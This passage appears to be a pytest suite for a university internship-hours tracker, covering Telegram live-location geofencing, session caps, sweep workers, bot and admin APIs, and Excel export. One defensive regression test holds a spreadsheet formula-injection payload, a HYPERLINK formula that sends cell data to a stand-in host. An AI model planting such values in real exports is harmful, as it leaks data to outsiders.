"""M65 — majburiy amaliyot: soat live location bo'yicha avtomatik (qaror LO).

    docker compose exec -T api python -m pytest -q tests/test_m65.py
"""
from __future__ import annotations

import os
import random
import sys
import uuid
from datetime import UTC, date, datetime, time, timedelta
from pathlib import Path

os.environ.setdefault("DATABASE_URL", "postgresql+asyncpg://ttpu:ttpu_secret@db:5432/ttpu_placement")
os.environ.setdefault("JWT_SECRET_KEY", "test-secret-test-secret-test-secret-32")
os.environ.setdefault("TELEGRAM_BOT_TOKEN", "test:token")
os.environ.setdefault("GEMINI_API_KEY", "test")
os.environ["ENVIRONMENT"] = "staging"
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import pytest  # noqa: E402
from sqlalchemy import select, text  # noqa: E402

from _helpers import program_id  # noqa: E402
from app.core import academic  # noqa: E402
from app.core.academic import TZ  # noqa: E402
from app.core.config import settings  # noqa: E402
from app.core.database import AsyncSessionLocal  # noqa: E402
from app.models.enums import UserRole  # noqa: E402
from app.models.event import NotificationOutbox  # noqa: E402
from app.models.practice import (  # noqa: E402
    PracticeCompany,
    PracticeRequirement,
    PracticeSession,
    StudentPractice,
)
from app.models.student import Student  # noqa: E402
from app.models.user import User  # noqa: E402
from app.services import practice_engine as engine  # noqa: E402
from app.services import practice_service as svc  # noqa: E402

SITE = (41.338, 69.334)
DAY = date(2030, 3, 4)          # dushanba; norma davri 2030-03-01..31
DEG_PER_M = 1 / 111_195         # kenglik bo'yicha ~1 m


@pytest.fixture(autouse=True)
async def _dispose():
    yield
    from app.core.database import engine as db_engine

    await db_engine.dispose()


def _stir() -> str:
    return str(random.randint(100_000_000, 999_999_999))


async def _purge(tg: int, stir: str | None = None) -> None:
    async with AsyncSessionLocal() as db:
        users = "SELECT id FROM users WHERE telegram_id = :t"
        reqs = ("SELECT requirement_id FROM student_practices WHERE student_id IN "
                f"(SELECT id FROM students WHERE user_id IN ({users}))")
        req_ids = [r[0] for r in (await db.execute(text(reqs), {"t": tg})).all()]
        for q in (
            f"DELETE FROM notification_outbox WHERE recipient_user_id IN ({users})",
            f"DELETE FROM students WHERE user_id IN ({users})",
            "DELETE FROM users WHERE telegram_id = :t",
        ):
            await db.execute(text(q), {"t": tg})
        if req_ids:
            await db.execute(text("DELETE FROM practice_requirements WHERE id = ANY(:i)"), {"i": req_ids})
        await db.execute(text("DELETE FROM practice_requirements WHERE title LIKE :p"), {"p": f"m65-{tg}%"})
        if stir:
            await db.execute(text("DELETE FROM practice_lookup_logs WHERE stir = :s"), {"s": stir})
            await db.execute(text("DELETE FROM practice_companies WHERE stir = :s"), {"s": stir})
        await db.commit()


async def _student(db, tg: int, *, course: int = 1) -> Student:
    user = User(telegram_id=tg, role=UserRole.STUDENT)
    db.add(user)
    await db.flush()
    st = Student(user_id=user.id, student_id_number=f"M65{tg}", first_name="Aziza", last_name="Karimova",
                 program_id=await program_id(db), cohort_year=academic.cohort_from_course(course),
                 registry_matched_at=datetime.now(UTC))
    db.add(st)
    await db.flush()
    return st


async def _requirement(db, tg: int, **kw) -> PracticeRequirement:
    vals = dict(title=f"m65-{tg}", course_year=1, required_hours=20,
                starts_on=date(2030, 3, 1), ends_on=date(2030, 3, 31))
    r = PracticeRequirement(**{**vals, **kw})
    db.add(r)
    await db.flush()
    return r


async def _world(**req_kw) -> tuple[int, str, uuid.UUID]:
    """Faol amaliyot (ofis nuqtasi qo'yilgan) — dvigatel testlari uchun."""
    tg, stir = 6_000_000 + random.randint(0, 999_999), _stir()
    async with AsyncSessionLocal() as db:
        st = await _student(db, tg)
        req = await _requirement(db, tg, **req_kw)
        co = PracticeCompany(stir=stir, name="M65 Kompaniya", source="registry", raw={})
        db.add(co)
        await db.flush()
        p = StudentPractice(student_id=st.id, requirement_id=req.id, company_id=co.id,
                            site_lat=SITE[0], site_lng=SITE[1], site_radius_m=150, status="active", flags=[])
        db.add(p)
        await db.commit()
        return tg, stir, p.id


def _at(minute: float, day: date = DAY, hour: int = 9) -> datetime:
    return datetime.combine(day, time(hour), tzinfo=TZ) + timedelta(minutes=minute)


async def _ping(pid, ts: datetime, *, inside=True, msg=1, live: int | None = 28800, acc=10.0, meters=None, fwd=False,
                lng_shift=0.0):
    off = (meters if meters is not None else (0 if inside else 1000)) * DEG_PER_M
    async with AsyncSessionLocal() as db:
        r = await engine.process_ping(db, pid, engine.PingInput(
            message_id=msg, ts=ts, latitude=SITE[0] + off, longitude=SITE[1] + lng_shift,
            accuracy_m=acc, live_period=live, is_forwarded=fwd,
        ), now=ts)
        await db.commit()
        return r


async def _run(pid, minutes, **kw):
    """Har `minutes` nuqtada ichkarida ping; oxirgi natija va barcha hodisalar."""
    events, last = [], None
    for m in minutes:
        last = await _ping(pid, _at(m), **kw)
        events += last.events
    return last, events


async def _state(pid):
    async with AsyncSessionLocal() as db:
        p = await db.get(StudentPractice, pid)
        sessions = (await db.scalars(select(PracticeSession).where(PracticeSession.practice_id == pid)
                                     .order_by(PracticeSession.started_at))).all()
        return p, sessions


def _types(events):
    return [e["type"] for e in events]


# ── Sof funksiyalar ──────────────────────────────────────────────────────────

def test_geofence_boundary_and_tashkent_day() -> None:
    assert abs(engine.haversine_m(*SITE, SITE[0] + 150 * DEG_PER_M, SITE[1]) - 150) < 0.5
    assert engine.classify(150.0, 150, 5) is True and engine.classify(150.1, 150, 5) is False
    assert engine.classify(10, 150, settings.PRACTICE_MAX_ACCURACY_M + 1) is None
    # 19:30 UTC = 00:30 Toshkent — keyingi kun.
    assert engine.local_date(datetime(2026, 10, 30, 19, 30, tzinfo=UTC)) == date(2026, 10, 31)


# ── Dvigatel ─────────────────────────────────────────────────────────────────

async def test_session_shorter_than_minimum_credits_nothing() -> None:
    tg, stir, pid = await _world()
    try:
        _, ev = await _run(pid, range(0, 60, 10))                      # 0..50 daqiqa
        assert _types(ev) == ["entered"]
        stop = await _ping(pid, _at(59), live=None)                     # live to'xtatildi
        closed = stop.events[0]
        assert closed["reason"] == "live_stopped" and closed["too_short"] and closed["credited_minutes"] == 0
        p, _ = await _state(pid)
        assert p.counted_minutes == 0
    finally:
        await _purge(tg, stir)


async def test_sixty_minutes_is_credited_and_grace_return_continues() -> None:
    tg, stir, pid = await _world()
    try:
        await _run(pid, (0, 10, 20, 30))
        out = await _ping(pid, _at(33), inside=False)
        assert _types(out.events) == ["left_grace"]
        back = await _ping(pid, _at(36))
        assert _types(back.events) == ["returned"]
        await _run(pid, (46, 56, 66))
        stop = await _ping(pid, _at(67), live=None)
        assert stop.events[0]["credited_minutes"] == 66
        p, sessions = await _state(pid)
        assert p.counted_minutes == 66 and len(sessions) == 1
    finally:
        await _purge(tg, stir)


async def test_signal_gap_splits_session() -> None:
    tg, stir, pid = await _world()
    try:
        await _run(pid, range(0, 70, 10))                              # 0..60
        r = await _ping(pid, _at(90))                                   # 30 daq jimlik > 15
        assert _types(r.events) == ["session_closed", "entered"]
        assert r.events[0]["reason"] == "signal_lost" and r.events[0]["credited_minutes"] == 60
    finally:
        await _purge(tg, stir)


async def test_daily_cap_four_hours_then_next_day_resets() -> None:
    tg, stir, pid = await _world()
    try:
        _, ev = await _run(pid, range(0, 250, 10))
        closed = [e for e in ev if e["type"] == "session_closed"]
        assert closed[0]["reason"] == "daily_cap" and closed[0]["credited_minutes"] == 240
        late = await _ping(pid, _at(260))
        assert late.reason == "daily_limit"
        tomorrow = await _ping(pid, _at(0, DAY + timedelta(days=1)))
        assert "entered" in _types(tomorrow.events)
        p, _ = await _state(pid)
        assert p.counted_minutes == 240
    finally:
        await _purge(tg, stir)


async def test_cap_waits_for_minimum_session_before_cutting() -> None:
    """Kunda 3s30d dan keyin 30 daq qoldi: ikkinchi sessiya 30-daqiqada EMAS, 60-da kesiladi
    (aks holda minimumga yetmay 0 bo'lib qolardi)."""
    tg, stir, pid = await _world()
    try:
        await _run(pid, range(0, 220, 10))
        await _ping(pid, _at(210), live=None, msg=1)                   # 210 daq yopildi
        await _run(pid, (300, 310, 320, 330), msg=2)
        _, s = await _state(pid)
        assert s[-1].ended_at is None                                  # 30 daq — hali ochiq
        _, ev = await _run(pid, (340, 350, 360), msg=2)
        closed = [e for e in ev if e["type"] == "session_closed"]
        assert closed and closed[0]["credited_minutes"] == 30 and closed[0]["reason"] == "daily_cap"
        p, _ = await _state(pid)
        assert p.counted_minutes == 240
    finally:
        await _purge(tg, stir)


async def test_completion_closes_session_and_marks_practice() -> None:
    tg, stir, pid = await _world(required_hours=1)
    try:
        _, ev = await _run(pid, range(0, 70, 10))
        assert "completed" in _types(ev)
        p, s = await _state(pid)
        assert p.status == "completed" and p.counted_minutes == 60 and s[0].end_reason == "completed"
        again = await _ping(pid, _at(80))
        assert again.reason == "completed"
    finally:
        await _purge(tg, stir)


async def test_rejections_static_forwarded_low_accuracy_stale_future_period() -> None:
    tg, stir, pid = await _world()
    try:
        assert (await _ping(pid, _at(0), live=None, msg=9)).reason == "static_location"
        assert (await _ping(pid, _at(1), fwd=True)).reason == "forwarded"
        assert (await _ping(pid, _at(2), acc=500)).reason == "low_accuracy"
        await _ping(pid, _at(5))
        assert (await _ping(pid, _at(4))).reason == "stale"
        assert (await _ping(pid, _at(0, date(2030, 4, 2)))).reason == "out_of_period"
        async with AsyncSessionLocal() as db:
            r = await engine.process_ping(db, pid, engine.PingInput(
                message_id=1, ts=_at(30), latitude=SITE[0], longitude=SITE[1], live_period=60,
            ), now=_at(20))
        assert r.reason == "invalid_ts"
    finally:
        await _purge(tg, stir)


async def test_needs_location_practice_is_not_counted() -> None:
    tg, stir, pid = await _world()
    try:
        async with AsyncSessionLocal() as db:
            p = await db.get(StudentPractice, pid)
            p.status = "needs_location"
            await db.commit()
        assert (await _ping(pid, _at(0))).reason == "not_active"
    finally:
        await _purge(tg, stir)


async def test_midnight_splits_by_tashkent_day() -> None:
    tg, stir, pid = await _world()
    try:
        for m in range(0, 60, 10):                                     # 23:00..23:50
            await _ping(pid, _at(m, hour=23))
        r = await _ping(pid, _at(2, DAY + timedelta(days=1), hour=0))  # 00:02 — signal hali bor
        closed = r.events[0]
        assert closed["reason"] == "day_end" and closed["raw_minutes"] == 50
        assert "entered" in _types(r.events)
    finally:
        await _purge(tg, stir)


async def test_work_window_limits_counting() -> None:
    tg, stir, pid = await _world(window_start=time(9), window_end=time(18))
    try:
        early = await _ping(pid, _at(0, hour=8))
        assert early.reason == "outside_window"
        await _run(pid, range(470, 570, 10))                           # 16:50..18:20, 18:00 da kesiladi
        _, s = await _state(pid)
        assert s[0].end_reason == "window_end" and s[0].raw_minutes == 60
    finally:
        await _purge(tg, stir)


async def test_spoof_flags_do_not_change_hours() -> None:
    tg, stir, pid = await _world()
    try:
        await _ping(pid, _at(0), lng_shift=0.05)                       # ~4 km narida
        await _ping(pid, _at(1), acc=0)                                 # bir daqiqada ofisda
        await _run(pid, range(10, 80, 10))
        await _ping(pid, _at(71), live=None)
        p, s = await _state(pid)
        assert {"zero_accuracy", "teleport"} <= set(s[0].flags)
        assert p.counted_minutes == 69
    finally:
        await _purge(tg, stir)


# Worker testlari HAQIQIY (yoki o'tgan) vaqt bilan: `_sweep_once` butun bazani ko'radi.
# Kelajak sanasi (2030) bilan chaqirilsa umumiy dev bazadagi BOSHQA talabalarning faol
# amaliyotini "failed" qilib, ularga xabar navbatga qo'yardi. Hozirgi vaqtda esa u faqat
# beat baribir yopadigan narsani yopadi.

def _today() -> date:
    return engine.local_date(datetime.now(UTC))


async def test_sweep_closes_silent_session_and_queues_message() -> None:
    from app.services import outbox_service
    from app.workers import practice_tasks

    now = datetime.now(UTC).replace(microsecond=0)
    tg, stir, pid = await _world(starts_on=_today() - timedelta(days=1), ends_on=_today() + timedelta(days=30))
    try:
        for m in range(80, 19, -10):                                   # oxirgi ping 20 daq oldin
            await _ping(pid, now - timedelta(minutes=m))
        await practice_tasks._sweep_once(now - timedelta(minutes=10))  # o'shanda 10 daq jim — ochiq
        _, s = await _state(pid)
        assert s[-1].ended_at is None
        await practice_tasks._sweep_once(now)                          # 20 daq > 15 — yopiladi
        p, s = await _state(pid)
        # Yarim tundan keyingi 1,5 soatda ping'lar kunga bo'linadi — shuning uchun yig'indi.
        assert s[-1].end_reason == "signal_lost" and p.counted_minutes == sum(x.credited_minutes for x in s)
        async with AsyncSessionLocal() as db:
            row = (await db.scalars(select(NotificationOutbox)
                                    .join(User, User.id == NotificationOutbox.recipient_user_id)
                                    .where(User.telegram_id == tg))).all()[-1]
        assert row.template_key in ("practice.notify.session_closed", "practice.notify.too_short")
        assert outbox_service.render(row.template_key, row.language, row.payload)
    finally:
        await _purge(tg, stir)


async def test_overdue_practice_fails_with_message() -> None:
    from app.workers import practice_tasks

    tg, stir, pid = await _world(starts_on=_today() - timedelta(days=30), ends_on=_today() - timedelta(days=1))
    try:
        await practice_tasks._sweep_once()
        p, _ = await _state(pid)
        assert p.status == "failed"
        async with AsyncSessionLocal() as db:
            keys = (await db.scalars(select(NotificationOutbox.template_key)
                                     .join(User, User.id == NotificationOutbox.recipient_user_id)
                                     .where(User.telegram_id == tg))).all()
        assert keys == ["practice.notify.failed"]
    finally:
        await _purge(tg, stir)


# ── API ──────────────────────────────────────────────────────────────────────

async def _client():
    import httpx

    from main import app

    return httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test/api/v1")


def _h(tg: int) -> dict:
    return {"Authorization": f"Bearer {settings.TELEGRAM_BOT_TOKEN}", "X-Telegram-Id": str(tg)}


async def _api_world(*, with_requirement=True) -> int:
    """Talaba + joriy davrdagi norma (bugun ichida)."""
    tg = 6_000_000 + random.randint(0, 999_999)
    today = engine.local_date(datetime.now(UTC))
    async with AsyncSessionLocal() as db:
        await _student(db, tg)
        if with_requirement:
            # Bazada boshqa faol norma bo'lsa ham shu tanlansin: eng erta boshlangani olinadi.
            await _requirement(db, tg, starts_on=today - timedelta(days=3650), ends_on=today + timedelta(days=30))
        await db.commit()
    return tg


async def test_bot_endpoints_reject_student_jwt() -> None:
    """Ping'dagi nuqta va vaqt Telegram'dan kelishi kerak — talaba JWT bilan o'zi yubora olmasin."""
    from app.core.security import create_access_token

    tg = await _api_world(with_requirement=False)
    try:
        async with AsyncSessionLocal() as db:
            user = await db.scalar(select(User).where(User.telegram_id == tg))
        jwt = {"Authorization": f"Bearer {create_access_token(str(user.id), 'STUDENT')}"}
        async with await _client() as c:
            r = await c.post("/practice/ping", headers=jwt, json={
                "message_id": 1, "ts": 1, "latitude": 1, "longitude": 1, "live_period": 60})
            assert r.status_code == 403
            assert (await c.get("/practice/status", headers=jwt)).status_code == 403
            r = await c.get("/practice/status", headers=_h(tg))
            assert r.status_code == 200 and r.json()["practice"] is None
    finally:
        await _purge(tg)


async def test_full_bot_flow_manual_company_site_and_ping() -> None:
    tg, stir = await _api_world(), _stir()
    try:
        async with await _client() as c:
            st = (await c.get("/practice/status", headers=_h(tg))).json()
            assert st["requirement"]["title"] == f"m65-{tg}" and st["practice"] is None

            r = await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": "12345"})
            assert r.status_code == 422
            r = await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": stir})
            assert r.json() == {"result": "not_found", "company": None}   # null provayder

            r = await c.post("/practice/apply", headers=_h(tg), json={"stir": stir})
            assert r.status_code == 422                                  # rozilik yo'q
            r = await c.post("/practice/apply", headers=_h(tg), json={"stir": stir, "location_consent": True})
            assert r.status_code == 422                                  # qo'lda ma'lumot yo'q
            r = await c.post("/practice/apply", headers=_h(tg), json={
                "stir": stir, "location_consent": True,
                "manual": {"name": "Talaba MChJ", "address": "Toshkent, Chilonzor 1"}})
            assert r.status_code == 201, r.text
            assert r.json()["status"] == "needs_location"
            r = await c.post("/practice/apply", headers=_h(tg), json={
                "stir": stir, "location_consent": True,
                "manual": {"name": "Talaba MChJ", "address": "Toshkent"}})
            assert r.status_code == 409

            r = await c.post("/practice/site", headers=_h(tg), json={"latitude": 91, "longitude": 0})
            assert r.status_code == 422
            r = await c.post("/practice/site", headers=_h(tg), json={"latitude": SITE[0], "longitude": SITE[1]})
            assert r.json()["status"] == "active"
            r = await c.post("/practice/site", headers=_h(tg), json={"latitude": SITE[0], "longitude": SITE[1]})
            assert r.status_code == 200 and r.json()["site_changes_left"] == 0
            r = await c.post("/practice/site", headers=_h(tg), json={"latitude": SITE[0], "longitude": SITE[1]})
            assert r.status_code == 409

            now = int(datetime.now(UTC).timestamp())
            r = await c.post("/practice/ping", headers=_h(tg), json={
                "message_id": 77, "ts": now, "latitude": SITE[0], "longitude": SITE[1],
                "accuracy_m": 8, "live_period": 28800})
            body = r.json()
            assert r.status_code == 200 and _types(body["events"]) == ["entered"]
            assert body["open_session"] is not None and body["company"]["name"] == "Talaba MChJ"
        async with AsyncSessionLocal() as db:
            p = await db.scalar(select(StudentPractice).join(Student).join(User, User.id == Student.user_id)
                                .where(User.telegram_id == tg))
            assert p.flags == ["company_from_student"]
    finally:
        await _purge(tg, stir)


class _FakeProvider:
    name = "fake"
    calls = 0

    async def lookup(self, stir):
        _FakeProvider.calls += 1
        return svc.CompanyInfo(stir=stir, name="Artel Electronics", legal_address="Toshkent",
                               director="A. Aliyev", status="active")


async def test_lookup_registry_company_cache_and_daily_limit(monkeypatch) -> None:
    monkeypatch.setattr(svc, "get_provider", lambda: _FakeProvider())
    monkeypatch.setattr(settings, "PRACTICE_LOOKUP_DAILY_LIMIT", 2)
    tg, stir, other, third = await _api_world(), _stir(), _stir(), _stir()
    try:
        async with await _client() as c:
            r = (await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": stir})).json()
            assert r["result"] == "found" and r["company"]["director"] == "A. Aliyev"
            calls = _FakeProvider.calls
            await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": stir})
            assert _FakeProvider.calls == calls                          # kesh — pullik so'rov yo'q
            await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": other})
            r = (await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": third})).json()
            assert r["result"] == "limit"
    finally:
        await _purge(tg, stir)
        await _purge(tg, other)


async def _staff(db, role: UserRole) -> tuple[User, dict]:
    from app.core.security import create_access_token

    u = User(corporate_email=f"m65.{uuid.uuid4().hex[:8]}@turin.uz", email_verified=True, role=role)
    db.add(u)
    await db.flush()
    return u, {"Authorization": f"Bearer {create_access_token(str(u.id), role.value)}"}


async def test_admin_requirements_monitoring_and_export() -> None:
    tg, stir, pid = await _world()
    try:
        async with AsyncSessionLocal() as db:
            officer, oh = await _staff(db, UserRole.PLACEMENT_OFFICER)
            tech, th = await _staff(db, UserRole.SUPER_ADMIN)
            req_id = (await db.get(StudentPractice, pid)).requirement_id
            await db.commit()
        async with await _client() as c:
            assert (await c.get("/admin/practice/requirements", headers=th)).status_code == 403
            body = {"title": f"m65-{tg}-b", "course_year": 2, "required_hours": 30,
                    "starts_on": "2030-03-01", "ends_on": "2030-02-01"}
            assert (await c.post("/admin/practice/requirements", headers=oh, json=body)).status_code == 422
            body["ends_on"] = "2030-05-01"
            r = await c.post("/admin/practice/requirements", headers=oh, json=body)
            assert r.status_code == 201
            new_id = r.json()["id"]
            r = await c.put(f"/admin/practice/requirements/{new_id}", headers=oh, json={**body, "is_active": False})
            assert r.status_code == 200
            assert (await c.delete(f"/admin/practice/requirements/{new_id}", headers=oh)).status_code == 204
            assert (await c.delete(f"/admin/practice/requirements/{req_id}", headers=oh)).status_code == 409

            await _run(pid, range(0, 70, 10))
            await _ping(pid, _at(70), live=None)
            r = await c.get("/admin/practice/students", headers=oh, params={"requirement_id": str(req_id)})
            item = r.json()["items"][0]
            assert item["counted_minutes"] == 60 and item["required_minutes"] == 1200
            s = (await c.get(f"/admin/practice/students/{pid}/sessions", headers=oh)).json()
            assert s[0]["end_reason"] == "live_stopped"
            summary = (await c.get("/admin/practice/summary", headers=oh,
                                   params={"requirement_id": str(req_id)})).json()
            assert summary == {"total": 1, "needs_location": 0, "active": 1, "completed": 0, "failed": 0}
            r = await c.get("/admin/practice/export.xlsx", headers=oh, params={"requirement_id": str(req_id)})
            assert r.status_code == 200 and r.content[:2] == b"PK"
            # Soatni qo'lda o'zgartirish yo'li yo'q.
            assert (await c.patch(f"/admin/practice/students/{pid}", headers=oh, json={})).status_code in (404, 405)
        async with AsyncSessionLocal() as db:
            await db.execute(text("DELETE FROM audit_log WHERE actor_id IN (:a, :b)"), {"a": officer.id, "b": tech.id})
            await db.execute(text("DELETE FROM users WHERE id IN (:a, :b)"), {"a": officer.id, "b": tech.id})
            await db.commit()
    finally:
        await _purge(tg, stir)


def test_bot_renders_events_in_every_language() -> None:
    from app.bot.handlers.practice import render_events

    body = {"events": [{"type": "entered"},
                       {"type": "session_closed", "reason": "daily_cap", "raw_minutes": 240,
                        "credited_minutes": 240, "too_short": False},
                       {"type": "completed"}],
            "company": {"name": "A&B"}, "counted_minutes": 1200, "required_minutes": 1200,
            "max_daily_minutes": 240, "min_session_minutes": 60}
    for lang in ("UZ", "RU", "EN"):
        out = render_events(body, lang, edited=True)
        assert len(out) == 4 and not any("practice." in s for s in out), out
        assert "A&amp;B" in out[0]
    # Tahrirlangan ping hodisasiz — jim (har bir necha soniyada keladi).
    assert render_events({"events": [], "inside": False, "distance_m": 300}, "UZ", edited=True) == []
    assert render_events({"events": [], "inside": False, "distance_m": 300, "radius_m": 150}, "UZ", edited=False)


# ── Mustaqil ko'rib chiqish topgan nuqsonlar (regressiya) ─────────────────────

async def test_export_writes_student_text_as_text_not_formula() -> None:
    """Talaba kiritgan "=HYPERLINK(...)" kompaniya nomi xodim Excel'ida formula bo'lmasin."""
    import io

    import openpyxl

    tg, stir, pid = await _world()
    try:
        async with AsyncSessionLocal() as db:
            p = await db.get(StudentPractice, pid)
            p.company.name = '=HYPERLINK("https://x.example/?"&A2,"Artel")'
            officer, oh = await _staff(db, UserRole.PLACEMENT_OFFICER)
            await db.commit()
        async with await _client() as c:
            r = await c.get("/admin/practice/export.xlsx", headers=oh,
                            params={"requirement_id": str(p.requirement_id)})
        cell = openpyxl.load_workbook(io.BytesIO(r.content)).active["D2"]
        assert cell.value.startswith("=HYPERLINK") and cell.data_type == "s"
        async with AsyncSessionLocal() as db:
            await db.execute(text("DELETE FROM audit_log WHERE actor_id = :a"), {"a": officer.id})
            await db.execute(text("DELETE FROM users WHERE id = :a"), {"a": officer.id})
            await db.commit()
    finally:
        await _purge(tg, stir)


async def test_practice_survives_course_rollover() -> None:
    """1-kurs normasi sentabrga cho'zilsa: kurs 2 ga oshgan kuni ham ping hisoblanadi."""
    tg, stir = 6_000_000 + random.randint(0, 999_999), _stir()
    try:
        async with AsyncSessionLocal() as db:
            st = await _student(db, tg, course=2)                     # kurs allaqachon oshgan
            req = await _requirement(db, tg, course_year=1, starts_on=_today() - timedelta(days=10),
                                     ends_on=_today() + timedelta(days=10))
            co = PracticeCompany(stir=stir, name="M65 Kompaniya", source="registry", raw={})
            db.add(co)
            await db.flush()
            db.add(StudentPractice(student_id=st.id, requirement_id=req.id, company_id=co.id, site_lat=SITE[0],
                                   site_lng=SITE[1], site_radius_m=150, status="active", flags=[]))
            await db.commit()
        async with await _client() as c:
            st = (await c.get("/practice/status", headers=_h(tg))).json()
            assert st["practice"]["status"] == "active"
            r = await c.post("/practice/ping", headers=_h(tg), json={
                "message_id": 5, "ts": int(datetime.now(UTC).timestamp()), "latitude": SITE[0],
                "longitude": SITE[1], "accuracy_m": 5, "live_period": 3600})
            assert r.status_code == 200 and _types(r.json()["events"]) == ["entered"]
    finally:
        await _purge(tg, stir)


async def test_lowered_norm_completes_instead_of_blocking() -> None:
    """Xodim normani 20 → 10 soatga tushirdi, talabada 12 soat bor: keyingi ping COMPLETED
    beradi ("kunlik limit" emas), davri tugaganda ham FAILED emas."""
    tg, stir, pid = await _world(required_hours=10)
    try:
        async with AsyncSessionLocal() as db:
            (await db.get(StudentPractice, pid)).counted_minutes = 720
            await db.commit()
        r = await _ping(pid, _at(0))
        assert _types(r.events) == ["completed"]
        p, _ = await _state(pid)
        assert p.status == "completed"
    finally:
        await _purge(tg, stir)

    tg, stir, pid = await _world(required_hours=10, starts_on=_today() - timedelta(days=30),
                                 ends_on=_today() - timedelta(days=1))
    try:
        async with AsyncSessionLocal() as db:
            (await db.get(StudentPractice, pid)).counted_minutes = 720
            await db.commit()
        async with AsyncSessionLocal() as db:
            practice, events = await engine.finish_overdue(db, pid, datetime.now(UTC))
            await db.commit()
        assert practice.status == "completed" and _types(events) == ["completed"]
    finally:
        await _purge(tg, stir)


async def test_student_entered_company_is_not_shared_between_students() -> None:
    """Birinchi talaba yozgan (xato) nom keyingisiga "topildi" bo'lib qotib qolmasin."""
    tg_a, tg_b, stir = await _api_world(), await _api_world(with_requirement=False), _stir()
    try:
        async with await _client() as c:
            r = await c.post("/practice/apply", headers=_h(tg_a), json={
                "stir": stir, "location_consent": True, "manual": {"name": "Xato nom", "address": "X"}})
            assert r.status_code == 201
            r = (await c.post("/practice/company/lookup", headers=_h(tg_b), json={"stir": stir})).json()
            assert r == {"result": "not_found", "company": None}
            r = await c.post("/practice/apply", headers=_h(tg_b), json={
                "stir": stir, "location_consent": True, "manual": {"name": "To'g'ri nom", "address": "Y"}})
            assert r.status_code == 201 and r.json()["company"]["name"] == "To'g'ri nom"
    finally:
        async with AsyncSessionLocal() as db:   # B — A ning normasida; norma A bilan o'chadi
            await db.execute(text("DELETE FROM students WHERE user_id IN (SELECT id FROM users WHERE telegram_id = :t)"),
                             {"t": tg_b})
            await db.execute(text("DELETE FROM users WHERE telegram_id = :t"), {"t": tg_b})
            await db.commit()
        await _purge(tg_a, stir)


async def test_null_provider_lookups_do_not_spend_daily_limit(monkeypatch) -> None:
    monkeypatch.setattr(settings, "PRACTICE_LOOKUP_DAILY_LIMIT", 1)
    tg, stir = await _api_world(), _stir()
    try:
        async with await _client() as c:
            for _ in range(3):   # xato terilgan STIR — pulsiz, kunga bloklamaydi
                r = (await c.post("/practice/company/lookup", headers=_h(tg), json={"stir": stir})).json()
                assert r["result"] == "not_found"
    finally:
        await _purge(tg, stir)


async def test_late_live_update_after_stop_does_not_open_session() -> None:
    """Yangilanishlar parallel ishlanadi: to'xtatishdan keyin kelgan eski live ping sessiya ochmasin."""
    tg, stir, pid = await _world()
    try:
        await _run(pid, range(0, 70, 10))
        await _ping(pid, _at(65), live=None)                           # to'xtatildi
        late = await _ping(pid, _at(62))                               # undan oldingi tahrir, kech keldi
        assert late.reason == "stale"
        _, s = await _state(pid)
        assert len(s) == 1 and s[0].end_reason == "live_stopped"
    finally:
        await _purge(tg, stir)


async def test_sweep_started_before_midnight_keeps_new_day_session() -> None:
    tg, stir, pid = await _world()
    try:
        await _ping(pid, _at(0, DAY + timedelta(days=1), hour=0) + timedelta(seconds=5))   # 00:00:05
        async with AsyncSessionLocal() as db:
            _, events = await engine.close_stale(db, pid, _at(0, hour=23) + timedelta(minutes=59, seconds=50))
            await db.commit()
        assert events == []
        _, s = await _state(pid)
        assert s[0].ended_at is None
    finally:
        await _purge(tg, stir)


async def test_menu_button_owned_by_requests_router_exits_practice_flow(monkeypatch) -> None:
    from app.bot import api_client
    from app.bot.texts import menu_label
    from tests import test_m45

    async def no_requests(tg):
        return []

    monkeypatch.setattr(api_client, "my_requests", no_requests)
    sent, state, _ = await test_m45._run(monkeypatch, "PracFlow:stir", {},
                                         text_=menu_label("menu.my_requests", "UZ"))
    assert state is None and test_m45._texts(sent)          # holat yopildi, arizalar handleri javob berdi


async def test_unverified_live_location_updates_are_silent(monkeypatch) -> None:
    from aiogram.fsm.storage.memory import MemoryStorage
    from aiogram.types import Chat, Location, Message, Update
    from aiogram.types import User as TgUser

    from _helpers import dispatcher
    from app.bot import api_client
    from tests import test_m45

    async def not_registered(tg):
        return {"completed": False, "verified": False}

    monkeypatch.setattr(api_client, "registration_status", not_registered)
    dp = dispatcher()
    monkeypatch.setattr(dp.fsm, "storage", MemoryStorage())
    bot = test_m45._bot()
    uid = 7_700_000_000 + random.randint(0, 99_999)
    now = datetime.now(UTC)
    for i in range(3):
        await dp.feed_update(bot, Update(update_id=i + 1, edited_message=Message(
            message_id=9, date=now, edit_date=int(now.timestamp()) + i, chat=Chat(id=uid, type="private"),
            from_user=TgUser(id=uid, is_bot=False, first_name="T"),
            location=Location(latitude=SITE[0], longitude=SITE[1], live_period=3600))))
    assert test_m45._texts(bot.session.sent) == []


# ── Talabaga progress ko'rsatish ─────────────────────────────────────────────

async def test_student_web_progress_is_read_only_and_has_pace() -> None:
    """Veb sahifa JWT bilan O'QIydi (soat yozolmaydi); "kuniga qancha kerak" hisobi qaytadi."""
    from app.core.security import create_access_token

    tg = await _api_world()
    try:
        async with AsyncSessionLocal() as db:
            user = await db.scalar(select(User).where(User.telegram_id == tg))
        jwt = {"Authorization": f"Bearer {create_access_token(str(user.id), 'STUDENT')}"}
        async with await _client() as c:
            r = await c.get("/my-practice", headers=jwt)
            assert r.status_code == 200 and r.json()["practice"] is None and r.json()["sessions"] == []
            await c.post("/practice/apply", headers=_h(tg), json={
                "stir": _stir(), "location_consent": True,
                "manual": {"name": "Talaba MChJ", "address": "Toshkent"}})
            await c.post("/practice/site", headers=_h(tg), json={"latitude": SITE[0], "longitude": SITE[1]})
            body = (await c.get("/my-practice", headers=jwt)).json()
            prc = body["practice"]
            assert prc["status"] == "active" and len(prc["recent_days"]) == 5
            assert prc["remaining_minutes"] == prc["required_minutes"] and prc["days_left"] >= 1
            assert prc["needed_per_day_minutes"] == -(-prc["remaining_minutes"] // prc["days_left"])
            assert body["sessions"] == []
            # yozish yo'li yo'q
            assert (await c.post("/my-practice", headers=jwt, json={})).status_code == 405
            assert (await c.post("/practice/ping", headers=jwt, json={
